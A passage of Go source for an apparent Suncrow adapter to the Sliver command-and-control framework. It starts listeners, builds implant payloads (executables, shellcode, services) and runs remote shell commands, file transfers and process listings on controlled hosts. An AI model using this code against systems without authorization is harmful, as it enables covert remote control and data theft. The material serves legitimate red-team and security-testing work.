//go:build linux

package main

import (
	"context"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"net/url"
	"path"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/rpcpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
	"google.golang.org/grpc"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/connectivity"
	"google.golang.org/grpc/credentials"
	"google.golang.org/grpc/credentials/insecure"
	"google.golang.org/grpc/status"
	"google.golang.org/protobuf/proto"
)

const maxGRPCMessage = 256 << 20

type credentialBundle struct {
	Cert  string `json:"cert"`
	Key   string `json:"key"`
	CA    string `json:"ca"`
	Token string `json:"token"`
}

type tokenAuth struct {
	token string
}

func (t tokenAuth) GetRequestMetadata(context.Context, ...string) (map[string]string, error) {
	return map[string]string{"Authorization": "Bearer " + t.token}, nil
}

func (tokenAuth) RequireTransportSecurity() bool {
	return true
}

func dialSliver(ctx context.Context, target targetConfig) (rpcpb.SliverRPCClient, *grpc.ClientConn, error) {
	u, err := url.Parse(strings.TrimSpace(target.Endpoint))
	if err != nil {
		return nil, nil, fmt.Errorf("invalid endpoint: %w", err)
	}
	if u.Scheme != "https" && u.Scheme != "grpc+tls" && u.Scheme != "unix" {
		return nil, nil, fmt.Errorf("unsupported endpoint scheme %q", u.Scheme)
	}
	var creds credentials.TransportCredentials
	network := "tcp"
	address := u.Host
	var callCreds grpc.DialOption
	if u.Scheme == "unix" {
		network = "unix"
		address = u.Path
		creds = insecure.NewCredentials()
	} else {
		var bundle credentialBundle
		if len(target.Credential) == 0 {
			return nil, nil, errors.New("credential is required")
		}
		if err := json.Unmarshal(target.Credential, &bundle); err != nil {
			return nil, nil, fmt.Errorf("credential JSON: %w", err)
		}
		bundle.Token = strings.TrimSpace(bundle.Token)
		if bundle.Token == "" {
			return nil, nil, errors.New("credential requires operator token")
		}
		tlsCfg, err := buildTLSConfig(u.Hostname(), bundle, target.TLSMode, target.TLSFingerprint)
		if err != nil {
			return nil, nil, err
		}
		creds = credentials.NewTLS(tlsCfg)
		callCreds = grpc.WithPerRPCCredentials(tokenAuth{token: bundle.Token})
	}
	dialer := func(ctx context.Context, _ string) (net.Conn, error) {
		// A nil Proxy is deliberate: HTTP_PROXY/HTTPS_PROXY/ALL_PROXY must not
		// change the provider trust boundary.
		d := net.Dialer{Timeout: 10 * time.Second, KeepAlive: 30 * time.Second}
		return d.DialContext(ctx, network, address)
	}
	options := []grpc.DialOption{
		grpc.WithTransportCredentials(creds),
		grpc.WithContextDialer(dialer),
		grpc.WithDefaultCallOptions(grpc.MaxCallRecvMsgSize(maxGRPCMessage)),
	}
	if callCreds != nil {
		options = append(options, callCreds)
	}
	conn, err := grpc.NewClient("passthrough:///"+address, options...)
	if err != nil {
		return nil, nil, err
	}
	conn.Connect()
	waitCtx, cancel := context.WithTimeout(ctx, 15*time.Second)
	defer cancel()
	for {
		state := conn.GetState()
		if state == connectivity.Ready {
			break
		}
		if !conn.WaitForStateChange(waitCtx, state) {
			_ = conn.Close()
			return nil, nil, fmt.Errorf("grpc connection: %w", waitCtx.Err())
		}
	}
	return rpcpb.NewSliverRPCClient(conn), conn, nil
}

func buildTLSConfig(serverName string, bundle credentialBundle, mode, fingerprint string) (*tls.Config, error) {
	if strings.TrimSpace(bundle.Cert) == "" || strings.TrimSpace(bundle.Key) == "" || strings.TrimSpace(bundle.CA) == "" {
		return nil, errors.New("credential requires cert, key and ca")
	}
	cert, err := tls.X509KeyPair([]byte(bundle.Cert), []byte(bundle.Key))
	if err != nil {
		return nil, fmt.Errorf("client certificate: %w", err)
	}
	roots := x509.NewCertPool()
	if !roots.AppendCertsFromPEM([]byte(bundle.CA)) {
		return nil, errors.New("ca certificate is not valid PEM")
	}
	pinned := strings.EqualFold(strings.TrimSpace(mode), "pinned")
	wantFingerprint := ""
	if pinned {
		wantFingerprint = normalizeFingerprint(fingerprint)
		if wantFingerprint == "" {
			return nil, errors.New("pinned TLS requires a fingerprint")
		}
	}
	cfg := &tls.Config{
		ServerName:   serverName,
		RootCAs:      roots,
		Certificates: []tls.Certificate{cert},
		MinVersion:   tls.VersionTLS12,
		// Sliver's server certificate is issued by the operator bundle CA with
		// SAN DNS:multiplayer, not the deployment hostname. The official
		// Sliver client therefore verifies the chain against the bundle CA
		// without hostname matching. Keep that trust anchor, optionally pin
		// the leaf fingerprint, and never offer insecure mode.
		InsecureSkipVerify: true,
		VerifyPeerCertificate: func(rawCerts [][]byte, _ [][]*x509.Certificate) error {
			if len(rawCerts) == 0 {
				return errors.New("server presented no certificate")
			}
			leaf, err := x509.ParseCertificate(rawCerts[0])
			if err != nil {
				return err
			}
			intermediates := x509.NewCertPool()
			for _, raw := range rawCerts[1:] {
				c, err := x509.ParseCertificate(raw)
				if err == nil {
					intermediates.AddCert(c)
				}
			}
			opts := x509.VerifyOptions{Roots: roots, Intermediates: intermediates}
			if _, err := leaf.Verify(opts); err != nil {
				return err
			}
			if pinned {
				sum := sha256.Sum256(rawCerts[0])
				if got := hex.EncodeToString(sum[:]); got != wantFingerprint {
					return fmt.Errorf("server certificate fingerprint mismatch: got %s", got)
				}
			}
			return nil
		},
	}
	return cfg, nil
}

func normalizeFingerprint(raw string) string {
	raw = strings.ToLower(strings.TrimSpace(raw))
	raw = strings.ReplaceAll(raw, ":", "")
	raw = strings.ReplaceAll(raw, " ", "")
	return raw
}

func testProvider(ctx context.Context, target targetConfig) (string, time.Duration, error) {
	started := time.Now()
	rpc, conn, err := dialSliver(ctx, target)
	if err != nil {
		return "", 0, err
	}
	defer conn.Close()
	v, err := rpc.GetVersion(ctx, &commonpb.Empty{})
	if err != nil {
		return "", 0, err
	}
	version := fmt.Sprintf("%d.%d.%d", v.GetMajor(), v.GetMinor(), v.GetPatch())
	if v.GetCommit() != "" {
		version += "+" + v.GetCommit()
	}
	return version, time.Since(started), nil
}

func syncSessions(ctx context.Context, rpc rpcpb.SliverRPCClient) ([]sessionSnapshot, error) {
	out := []sessionSnapshot{}
	sessions, err := rpc.GetSessions(ctx, &commonpb.Empty{})
	if err != nil {
		return nil, err
	}
	for _, s := range sessions.GetSessions() {
		out = append(out, sessionSnapshot{
			ExternalID:    s.GetID(),
			SessionKind:   "interactive",
			SliverName:    s.GetName(),
			Hostname:      s.GetHostname(),
			Username:      s.GetUsername(),
			OS:            s.GetOS(),
			Arch:          s.GetArch(),
			PID:           int(s.GetPID()),
			ProcessName:   s.GetFilename(),
			Transport:     s.GetTransport(),
			RemoteAddress: s.GetRemoteAddress(),
			ActiveC2:      s.GetActiveC2(),
			ProxyURL:      s.GetProxyURL(),
			Version:       s.GetVersion(),
			Integrity:     s.GetIntegrity(),
			PeerID:        fmt.Sprintf("%d", s.GetPeerID()),
			IsAdmin:       isAdminUser(s.GetUsername()),
			IsDead:        s.GetIsDead(),
			FirstContact:  s.GetFirstContact(),
			LastCheckin:   s.GetLastCheckin(),
		})
	}
	beacons, err := rpc.GetBeacons(ctx, &commonpb.Empty{})
	if err != nil {
		return nil, err
	}
	for _, b := range beacons.GetBeacons() {
		intervalSeconds, jitterPercent := beaconTiming(b.GetInterval(), b.GetJitter())
		out = append(out, sessionSnapshot{
			ExternalID:    b.GetID(),
			SessionKind:   "beacon",
			SliverName:    b.GetName(),
			Hostname:      b.GetHostname(),
			Username:      b.GetUsername(),
			OS:            b.GetOS(),
			Arch:          b.GetArch(),
			PID:           int(b.GetPID()),
			ProcessName:   b.GetFilename(),
			Transport:     b.GetTransport(),
			RemoteAddress: b.GetRemoteAddress(),
			ActiveC2:      b.GetActiveC2(),
			ProxyURL:      b.GetProxyURL(),
			Version:       b.GetVersion(),
			Integrity:     b.GetIntegrity(),
			PeerID:        "",
			IsAdmin:       isAdminUser(b.GetUsername()),
			IsDead:        b.GetIsDead(),
			FirstContact:  b.GetFirstContact(),
			LastCheckin:   b.GetLastCheckin(),
			NextCheckin:   b.GetNextCheckin(),
			Interval:      intervalSeconds,
			Jitter:        jitterPercent,
		})
	}
	return out, nil
}

func syncListeners(ctx context.Context, rpc rpcpb.SliverRPCClient) ([]listenerSnapshot, error) {
	jobs, err := rpc.GetJobs(ctx, &commonpb.Empty{})
	if err != nil {
		return nil, err
	}
	out := []listenerSnapshot{}
	for _, job := range jobs.GetActive() {
		if job == nil {
			continue
		}
		out = append(out, jobSnapshot(job))
	}
	return out, nil
}

func jobSnapshot(job *clientpb.Job) listenerSnapshot {
	domains := append([]string(nil), job.GetDomains()...)
	return listenerSnapshot{
		ExternalJobID: fmt.Sprintf("%d", job.GetID()),
		Name:          job.GetName(),
		Description:   job.GetDescription(),
		Protocol:      jobProtocol(job),
		Port:          int(job.GetPort()),
		Domains:       domains,
		ProfileName:   job.GetProfileName(),
	}
}

func jobProtocol(job *clientpb.Job) string {
	if job == nil {
		return ""
	}
	switch strings.ToLower(strings.TrimSpace(job.GetName())) {
	case "mtls", "http", "https", "dns", "wg":
		return strings.ToLower(strings.TrimSpace(job.GetName()))
	}
	return strings.ToLower(strings.TrimSpace(job.GetProtocol()))
}

var payloadNameRE = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9_-]{0,63}$`)

const maxAdapterPayloadBytes = 32 << 20

func normalizeListenerHost(raw string) (string, error) {
	host := strings.TrimSpace(raw)
	if host == "" {
		return "", nil
	}
	if len(host) > 255 {
		return "", errors.New("listener host is too long")
	}
	if strings.ContainsAny(host, " \t\r\n/\\@?#*") {
		return "", errors.New("listener host contains invalid characters")
	}
	if net.ParseIP(host) != nil {
		return host, nil
	}
	if strings.Contains(host, ":") {
		return "", errors.New("listener host must be an IP address or hostname")
	}
	for _, label := range strings.Split(strings.TrimSuffix(host, "."), ".") {
		if label == "" || len(label) > 63 || label[0] == '-' || label[len(label)-1] == '-' {
			return "", errors.New("listener host is not a valid hostname")
		}
		for _, r := range label {
			if (r < 'a' || r > 'z') && (r < 'A' || r > 'Z') && (r < '0' || r > '9') && r != '-' && r != '_' {
				return "", errors.New("listener host is not a valid hostname")
			}
		}
	}
	return host, nil
}

func normalizeListenerDomain(raw string) (string, error) {
	domain := strings.TrimSuffix(strings.ToLower(strings.TrimSpace(raw)), ".")
	if domain == "" {
		return "", nil
	}
	if len(domain) > 253 {
		return "", errors.New("listener domain is too long")
	}
	if strings.ContainsAny(domain, " \t\r\n/\\@?#*") {
		return "", errors.New("listener domain contains invalid characters")
	}
	for _, label := range strings.Split(domain, ".") {
		if label == "" || len(label) > 63 || label[0] == '-' || label[len(label)-1] == '-' {
			return "", errors.New("listener domain is not valid")
		}
		for _, r := range label {
			if (r < 'a' || r > 'z') && (r < '0' || r > '9') && r != '-' {
				return "", errors.New("listener domain is not valid")
			}
		}
	}
	return domain, nil
}

func normalizeListenerDomains(raw []string, singular string) ([]string, error) {
	out := []string{}
	seen := map[string]bool{}
	add := func(value string) error {
		domain, err := normalizeListenerDomain(value)
		if err != nil {
			return err
		}
		if domain != "" && !seen[domain] {
			seen[domain] = true
			out = append(out, domain)
		}
		return nil
	}
	if err := add(singular); err != nil {
		return nil, err
	}
	for _, item := range raw {
		if err := add(item); err != nil {
			return nil, err
		}
	}
	if len(out) > 64 {
		return nil, errors.New("at most 64 domains are allowed")
	}
	return out, nil
}

func validPort(port int) bool {
	return port > 0 && port <= 65535
}

func normalizeListenerSpec(spec listenerSpec) (listenerSpec, error) {
	spec.Protocol = strings.ToLower(strings.TrimSpace(spec.Protocol))
	host, err := normalizeListenerHost(spec.Host)
	if err != nil {
		return listenerSpec{}, err
	}
	spec.Host = host
	domains, err := normalizeListenerDomains(spec.Domains, spec.Domain)
	if err != nil {
		return listenerSpec{}, err
	}
	spec.Domain = ""
	if len(domains) > 0 {
		spec.Domain = domains[0]
	}
	spec.Domains = domains
	if spec.Port < 0 || spec.Port > 65535 {
		return listenerSpec{}, errors.New("listener port must be between 1 and 65535")
	}
	if spec.LongPollTimeoutMS < 0 || spec.LongPollJitterMS < 0 {
		return listenerSpec{}, errors.New("long-poll timeout and jitter must not be negative")
	}
	const maxLongPollMS = int64(24 * time.Hour / time.Millisecond)
	if spec.LongPollTimeoutMS > maxLongPollMS || spec.LongPollJitterMS > maxLongPollMS {
		return listenerSpec{}, errors.New("long-poll timeout or jitter exceeds 24 hours")
	}

	switch spec.Protocol {
	case "mtls":
		if len(spec.Domains) > 0 {
			return listenerSpec{}, errors.New("domains are only valid for http, https and dns listeners")
		}
		if spec.ACME || spec.DisableOTP || spec.LongPollTimeoutMS > 0 || spec.LongPollJitterMS > 0 {
			return listenerSpec{}, errors.New("mtls listener does not support domain, ACME, OTP or long-poll options")
		}
		if spec.Port == 0 {
			spec.Port = 4444
		}
		spec.WGNPort, spec.WGKeyPort = 0, 0
	case "http", "https":
		if len(spec.Domains) > 1 {
			return listenerSpec{}, errors.New("http/https listeners accept at most one domain")
		}
		if spec.ACME && spec.Protocol != "https" {
			return listenerSpec{}, errors.New("ACME is only valid for https listeners")
		}
		if spec.Port == 0 {
			if spec.Protocol == "https" {
				spec.Port = 443
			} else {
				spec.Port = 80
			}
		}
		spec.WGNPort, spec.WGKeyPort = 0, 0
	case "dns":
		if len(spec.Domains) == 0 {
			return listenerSpec{}, errors.New("dns listener requires at least one domain")
		}
		if spec.ACME || spec.DisableOTP || spec.LongPollTimeoutMS > 0 || spec.LongPollJitterMS > 0 {
			return listenerSpec{}, errors.New("dns listener does not support ACME, disabling OTP or long-poll options")
		}
		if spec.Port == 0 {
			spec.Port = 53
		}
		spec.WGNPort, spec.WGKeyPort = 0, 0
	case "wg":
		if len(spec.Domains) > 0 {
			return listenerSpec{}, errors.New("wg listener does not accept domains")
		}
		if spec.ACME || spec.DisableOTP || spec.LongPollTimeoutMS > 0 || spec.LongPollJitterMS > 0 {
			return listenerSpec{}, errors.New("wg listener does not support ACME, OTP or long-poll options")
		}
		if spec.Port == 0 {
			spec.Port = 53
		}
		if spec.WGNPort == 0 {
			spec.WGNPort = 8888
		}
		if spec.WGKeyPort == 0 {
			spec.WGKeyPort = 1337
		}
		if !validPort(spec.WGNPort) || !validPort(spec.WGKeyPort) {
			return listenerSpec{}, errors.New("wg nport and key-port must be between 1 and 65535")
		}
		if spec.WGNPort == spec.WGKeyPort {
			return listenerSpec{}, errors.New("wg nport and key-port must be different")
		}
	default:
		return listenerSpec{}, fmt.Errorf("unsupported listener protocol %q", spec.Protocol)
	}
	if !validPort(spec.Port) {
		return listenerSpec{}, errors.New("listener port must be between 1 and 65535")
	}
	return spec, nil
}

func normalizePayloadC2URL(raw string) (string, string, error) {
	value := strings.TrimSpace(raw)
	if value == "" || len(value) > 2048 {
		return "", "", errors.New("c2_url is required and must be <= 2048 bytes")
	}
	u, err := url.Parse(value)
	if err != nil {
		return "", "", fmt.Errorf("invalid c2_url: %w", err)
	}
	scheme := strings.ToLower(u.Scheme)
	switch scheme {
	case "mtls", "http", "https", "dns", "wg":
	default:
		return "", "", errors.New("c2_url scheme must be mtls, http, https, dns or wg")
	}
	if u.User != nil || u.Fragment != "" {
		return "", "", errors.New("c2_url must not contain userinfo or a fragment")
	}
	host := u.Hostname()
	if host == "" || host == "*" || host == "0.0.0.0" || host == "::" {
		return "", "", errors.New("c2_url must contain a reachable host, not a wildcard/unspecified address")
	}
	if port := u.Port(); port != "" {
		n, err := strconv.Atoi(port)
		if err != nil || !validPort(n) {
			return "", "", errors.New("c2_url port must be between 1 and 65535")
		}
	}
	return scheme, value, nil
}

func normalizePayloadSpec(spec payloadSpec) (payloadSpec, error) {
	spec.Name = strings.TrimSpace(spec.Name)
	if !payloadNameRE.MatchString(spec.Name) {
		return payloadSpec{}, errors.New("payload name must match [A-Za-z0-9][A-Za-z0-9_-]{0,63}")
	}
	spec.OS = strings.ToLower(strings.TrimSpace(spec.OS))
	switch spec.OS {
	case "windows", "linux", "darwin", "freebsd", "openbsd":
	default:
		return payloadSpec{}, errors.New("payload os must be windows, linux, darwin, freebsd or openbsd")
	}
	spec.Arch = strings.ToLower(strings.TrimSpace(spec.Arch))
	switch spec.Arch {
	case "amd64", "arm64", "386", "arm":
	default:
		return payloadSpec{}, errors.New("payload arch must be amd64, arm64, 386 or arm")
	}
	spec.Format = strings.ToLower(strings.TrimSpace(spec.Format))
	if spec.Format == "" {
		spec.Format = "executable"
	}
	switch spec.Format {
	case "executable", "shared_lib", "shellcode", "service":
	default:
		return payloadSpec{}, errors.New("payload format must be executable, shared_lib, shellcode or service")
	}
	if !spec.IsBeacon {
		spec.BeaconIntervalSeconds = 0
		spec.BeaconJitterPercent = 0
	} else {
		if spec.BeaconIntervalSeconds == 0 {
			spec.BeaconIntervalSeconds = 60
		}
		if spec.BeaconIntervalSeconds < 1 || spec.BeaconIntervalSeconds > 86400 {
			return payloadSpec{}, errors.New("beacon_interval_seconds must be between 1 and 86400")
		}
		if spec.BeaconJitterPercent < 0 || spec.BeaconJitterPercent > 100 {
			return payloadSpec{}, errors.New("beacon_jitter_percent must be between 0 and 100")
		}
	}
	scheme, normalizedURL, err := normalizePayloadC2URL(spec.C2URL)
	if err != nil {
		return payloadSpec{}, err
	}
	spec.C2URL = normalizedURL
	if scheme == "wg" {
		if spec.WGNPort == 0 {
			spec.WGNPort = 8888
		}
		if spec.WGKeyPort == 0 {
			spec.WGKeyPort = 1337
		}
		if !validPort(spec.WGNPort) || !validPort(spec.WGKeyPort) || spec.WGNPort == spec.WGKeyPort {
			return payloadSpec{}, errors.New("wg nport and key-port must be distinct ports between 1 and 65535")
		}
		spec.WGPeerTunIP = strings.TrimSpace(spec.WGPeerTunIP)
		if spec.WGPeerTunIP != "" {
			ip := net.ParseIP(spec.WGPeerTunIP)
			if ip == nil {
				return payloadSpec{}, errors.New("wg peer tun IP must be a valid IP address")
			}
			if ip.Equal(net.ParseIP("100.64.0.1")) {
				return payloadSpec{}, errors.New("wg peer tun IP conflicts with the Sliver server tunnel IP 100.64.0.1; omit it to auto-assign")
			}
		}
	} else {
		spec.WGNPort, spec.WGKeyPort, spec.WGPeerTunIP = 0, 0, ""
	}
	return spec, nil
}

func payloadOutputFormat(format string) (clientpb.OutputFormat, error) {
	switch format {
	case "executable":
		return clientpb.OutputFormat_EXECUTABLE, nil
	case "shared_lib":
		return clientpb.OutputFormat_SHARED_LIB, nil
	case "shellcode":
		return clientpb.OutputFormat_SHELLCODE, nil
	case "service":
		return clientpb.OutputFormat_SERVICE, nil
	default:
		return clientpb.OutputFormat_EXECUTABLE, fmt.Errorf("unsupported output format %q", format)
	}
}

func buildImplantConfig(spec payloadSpec) (payloadSpec, *clientpb.ImplantConfig, error) {
	normalized, err := normalizePayloadSpec(spec)
	if err != nil {
		return payloadSpec{}, nil, err
	}
	format, err := payloadOutputFormat(normalized.Format)
	if err != nil {
		return payloadSpec{}, nil, err
	}
	scheme, _, err := normalizePayloadC2URL(normalized.C2URL)
	if err != nil {
		return payloadSpec{}, nil, err
	}
	intervalNS := int64(time.Duration(normalized.BeaconIntervalSeconds) * time.Second)
	jitterNS := intervalNS * int64(normalized.BeaconJitterPercent) / 100
	cfg := &clientpb.ImplantConfig{
		GOOS:                normalized.OS,
		GOARCH:              normalized.Arch,
		TemplateName:        "sliver",
		IsBeacon:            normalized.IsBeacon,
		BeaconInterval:      intervalNS,
		BeaconJitter:        jitterNS,
		Format:              format,
		IsSharedLib:         normalized.Format == "shared_lib",
		IsService:           normalized.Format == "service",
		IsShellcode:         normalized.Format == "shellcode",
		C2:                  []*clientpb.ImplantC2{{URL: normalized.C2URL}},
		HTTPC2ConfigName:    "default",
		ConnectionStrategy:  "s",
		ReconnectInterval:   int64(time.Second),
		PollTimeout:         int64(time.Second),
		MaxConnectionErrors: 20,
		NetGoEnabled:        true,
	}
	switch scheme {
	case "mtls":
		cfg.IncludeMTLS = true
	case "http", "https":
		cfg.IncludeHTTP = true
	case "dns":
		cfg.IncludeDNS = true
	case "wg":
		cfg.IncludeWG = true
		cfg.WGPeerTunIP = normalized.WGPeerTunIP
		cfg.WGTcpCommsPort = uint32(normalized.WGNPort)
		cfg.WGKeyExchangePort = uint32(normalized.WGKeyPort)
	}
	return normalized, cfg, nil
}

func httpListenerRequest(spec listenerSpec, secure bool) *clientpb.HTTPListenerReq {
	return &clientpb.HTTPListenerReq{
		Domain:          spec.Domain,
		Host:            spec.Host,
		Port:            uint32(spec.Port),
		Secure:          secure,
		ACME:            spec.ACME,
		EnforceOTP:      !spec.DisableOTP,
		LongPollTimeout: int64(time.Duration(spec.LongPollTimeoutMS) * time.Millisecond),
		LongPollJitter:  int64(time.Duration(spec.LongPollJitterMS) * time.Millisecond),
	}
}

func startListener(ctx context.Context, rpc rpcpb.SliverRPCClient, raw listenerSpec) (listenerSnapshot, error) {
	spec, err := normalizeListenerSpec(raw)
	if err != nil {
		return listenerSnapshot{}, err
	}
	var jobID uint32
	switch spec.Protocol {
	case "mtls":
		resp, err := rpc.StartMTLSListener(ctx, &clientpb.MTLSListenerReq{
			Host: spec.Host,
			Port: uint32(spec.Port),
		})
		if err != nil {
			return listenerSnapshot{}, err
		}
		jobID = resp.GetJobID()
	case "http", "https":
		req := httpListenerRequest(spec, spec.Protocol == "https")
		var resp *clientpb.ListenerJob
		if spec.Protocol == "https" {
			resp, err = rpc.StartHTTPSListener(ctx, req)
		} else {
			resp, err = rpc.StartHTTPListener(ctx, req)
		}
		if err != nil {
			return listenerSnapshot{}, err
		}
		jobID = resp.GetJobID()
	case "dns":
		resp, err := rpc.StartDNSListener(ctx, &clientpb.DNSListenerReq{
			Domains:    append([]string(nil), spec.Domains...),
			Host:       spec.Host,
			Port:       uint32(spec.Port),
			EnforceOTP: !spec.DisableOTP,
		})
		if err != nil {
			return listenerSnapshot{}, err
		}
		jobID = resp.GetJobID()
	case "wg":
		resp, err := rpc.StartWGListener(ctx, &clientpb.WGListenerReq{
			Host:    spec.Host,
			Port:    uint32(spec.Port),
			NPort:   uint32(spec.WGNPort),
			KeyPort: uint32(spec.WGKeyPort),
		})
		if err != nil {
			return listenerSnapshot{}, err
		}
		jobID = resp.GetJobID()
	}
	if jobID == 0 {
		return listenerSnapshot{}, errors.New("Sliver returned an empty listener job id")
	}
	externalJobID := strconv.FormatUint(uint64(jobID), 10)

	// Start* returns only the job id. Re-read GetJobs for the full snapshot;
	// if the job is not visible yet, synthesize the same shape from the
	// normalized request so the DB always records the started listener.
	snapshot := listenerSnapshot{
		ExternalJobID: externalJobID,
		Name:          spec.Protocol + "-" + externalJobID,
		Description:   "started via Suncrow",
		Protocol:      spec.Protocol,
		Port:          spec.Port,
		Domains:       append([]string(nil), spec.Domains...),
		Host:          spec.Host,
	}
	if jobs, err := rpc.GetJobs(ctx, &commonpb.Empty{}); err == nil {
		for _, job := range jobs.GetActive() {
			if job != nil && strconv.FormatUint(uint64(job.GetID()), 10) == externalJobID {
				snapshot = jobSnapshot(job)
				snapshot.ExternalJobID = externalJobID
				if snapshot.Name == "" {
					snapshot.Name = spec.Protocol + "-" + externalJobID
				}
				if snapshot.Description == "" {
					snapshot.Description = "started via Suncrow"
				}
				snapshot.Protocol = spec.Protocol
				if snapshot.Port == 0 {
					snapshot.Port = spec.Port
				}
				if len(snapshot.Domains) == 0 {
					snapshot.Domains = append([]string(nil), spec.Domains...)
				}
				break
			}
		}
	}
	snapshot.Host = spec.Host
	return snapshot, nil
}

func killListener(ctx context.Context, rpc rpcpb.SliverRPCClient, externalJobID string) error {
	id, err := strconv.ParseUint(strings.TrimSpace(externalJobID), 10, 32)
	if err != nil || id == 0 {
		return errors.New("invalid listener job id")
	}
	resp, err := rpc.KillJob(ctx, &clientpb.KillJobReq{ID: uint32(id)})
	if err != nil {
		if isSliverNotFound(err) {
			return nil
		}
		return err
	}
	if !resp.GetSuccess() {
		return fmt.Errorf("Sliver did not stop listener job %d", id)
	}
	return nil
}

func generatePayload(ctx context.Context, rpc rpcpb.SliverRPCClient, raw payloadSpec) (generatedPayload, error) {
	spec, cfg, err := buildImplantConfig(raw)
	if err != nil {
		return generatedPayload{}, err
	}
	resp, err := rpc.Generate(ctx, &clientpb.GenerateReq{Name: spec.Name, Config: cfg})
	if err != nil {
		return generatedPayload{}, err
	}
	file := resp.GetFile()
	if file == nil || len(file.GetData()) == 0 {
		_ = deletePayloadBuild(context.WithoutCancel(ctx), rpc, spec.Name)
		return generatedPayload{}, errors.New("Sliver returned an empty payload")
	}
	if len(file.GetData()) > maxAdapterPayloadBytes {
		_ = deletePayloadBuild(context.WithoutCancel(ctx), rpc, spec.Name)
		return generatedPayload{}, fmt.Errorf("generated payload exceeds %d bytes", maxAdapterPayloadBytes)
	}
	filename := strings.TrimSpace(file.GetName())
	if filename == "" {
		filename = spec.Name
	}
	return generatedPayload{
		Name:                  resp.GetImplantName(),
		ImplantBuildID:        resp.GetImplantBuildID(),
		Filename:              filename,
		Format:                spec.Format,
		OS:                    spec.OS,
		Arch:                  spec.Arch,
		IsBeacon:              spec.IsBeacon,
		BeaconIntervalSeconds: spec.BeaconIntervalSeconds,
		BeaconJitterPercent:   spec.BeaconJitterPercent,
		C2URL:                 spec.C2URL,
		Data:                  append([]byte(nil), file.GetData()...),
	}, nil
}

func deletePayloadBuild(ctx context.Context, rpc rpcpb.SliverRPCClient, name string) error {
	name = strings.TrimSpace(name)
	if !payloadNameRE.MatchString(name) {
		return errors.New("invalid payload build name")
	}
	if _, err := rpc.DeleteImplantBuild(ctx, &clientpb.DeleteReq{Name: name}); err != nil {
		if isSliverNotFound(err) {
			return nil
		}
		return err
	}
	return nil
}

func isSliverNotFound(err error) bool {
	if err == nil {
		return false
	}
	if status.Code(err) == codes.NotFound {
		return true
	}
	message := strings.ToLower(err.Error())
	return strings.Contains(message, "record not found") || strings.Contains(message, "not found")
}

func beaconTiming(intervalNS, jitterNS int64) (int64, int64) {
	if intervalNS <= 0 {
		return 0, 0
	}
	intervalSeconds := int64(time.Duration(intervalNS) / time.Second)
	if jitterNS <= 0 {
		return intervalSeconds, 0
	}
	jitterPercent := jitterNS * 100 / intervalNS
	if jitterPercent < 0 {
		jitterPercent = 0
	}
	if jitterPercent > 100 {
		jitterPercent = 100
	}
	return intervalSeconds, jitterPercent
}

func isAdminUser(username string) bool {
	u := strings.ToLower(strings.TrimSpace(username))
	return u == "root" || u == "administrator" || strings.HasSuffix(u, "\\administrator") || strings.HasSuffix(u, "/root")
}

func rpcRequest(beacon bool, externalID string) *commonpb.Request {
	req := &commonpb.Request{Timeout: 30}
	if beacon {
		req.Async = true
		req.BeaconID = externalID
	} else {
		req.SessionID = externalID
	}
	return req
}

func taskID(resp *commonpb.Response) string {
	if resp == nil || !resp.GetAsync() {
		return ""
	}
	return resp.GetTaskID()
}

func runTask(ctx context.Context, rpc rpcpb.SliverRPCClient, req request) (outcome, error) {
	beacon := strings.EqualFold(req.SessionKind, "beacon")
	r := rpcRequest(beacon, req.ExternalID)
	spec := req.Spec
	switch strings.TrimSpace(spec.Kind) {
	case "exec":
		argv := spec.Argv
		if strings.TrimSpace(spec.ShellCommand) != "" {
			if strings.EqualFold(req.TargetOS, "windows") {
				argv = []string{"cmd.exe", "/c", spec.ShellCommand}
			} else {
				argv = []string{"/bin/sh", "-c", spec.ShellCommand}
			}
		}
		if len(argv) == 0 {
			return outcome{}, errors.New("exec requires argv or shell_command")
		}
		res, err := rpc.Execute(ctx, &sliverpb.ExecuteReq{
			Path:    argv[0],
			Args:    argv[1:],
			Output:  true,
			Request: r,
		})
		if err != nil {
			return outcome{}, err
		}
		if id := taskID(res.GetResponse()); id != "" {
			return outcome{Done: false, ExternalTaskID: id}, nil
		}
		exit := int(res.GetStatus())
		return outcome{Done: true, Stdout: res.GetStdout(), Stderr: res.GetStderr(), ExitCode: &exit}, nil
	case "ls":
		res, err := rpc.Ls(ctx, &sliverpb.LsReq{Path: spec.Path, Request: r})
		if err != nil {
			return outcome{}, err
		}
		if id := taskID(res.GetResponse()); id != "" {
			return outcome{Done: false, ExternalTaskID: id}, nil
		}
		return outcome{Done: true, Stdout: []byte(formatLs(res))}, nil
	case "download":
		res, err := rpc.Download(ctx, &sliverpb.DownloadReq{
			Path: spec.Path, MaxBytes: 32 << 20, RestrictedToFile: true, Request: r,
		})
		if err != nil {
			return outcome{}, err
		}
		if id := taskID(res.GetResponse()); id != "" {
			return outcome{Done: false, ExternalTaskID: id}, nil
		}
		if !res.GetExists() {
			return outcome{}, fmt.Errorf("remote path does not exist: %s", spec.Path)
		}
		return outcome{
			Done:         true,
			ArtifactData: res.GetData(),
			FileName:     path.Base(strings.ReplaceAll(spec.Path, `\`, "/")),
			ContentType:  "application/octet-stream",
		}, nil
	case "upload":
		res, err := rpc.Upload(ctx, &sliverpb.UploadReq{
			Path: spec.Path, Data: spec.Data, Overwrite: true, Request: r,
		})
		if err != nil {
			return outcome{}, err
		}
		if id := taskID(res.GetResponse()); id != "" {
			return outcome{Done: false, ExternalTaskID: id}, nil
		}
		return outcome{Done: true, Stdout: []byte(fmt.Sprintf("wrote %d file(s) to %s", res.GetWrittenFiles(), res.GetPath()))}, nil
	case "ps":
		res, err := rpc.Ps(ctx, &sliverpb.PsReq{FullInfo: true, Request: r})
		if err != nil {
			return outcome{}, err
		}
		if id := taskID(res.GetResponse()); id != "" {
			return outcome{Done: false, ExternalTaskID: id}, nil
		}
		return outcome{Done: true, Stdout: []byte(formatPs(res))}, nil
	case "pwd":
		res, err := rpc.Pwd(ctx, &sliverpb.PwdReq{Request: r})
		if err != nil {
			return outcome{}, err
		}
		if id := taskID(res.GetResponse()); id != "" {
			return outcome{Done: false, ExternalTaskID: id}, nil
		}
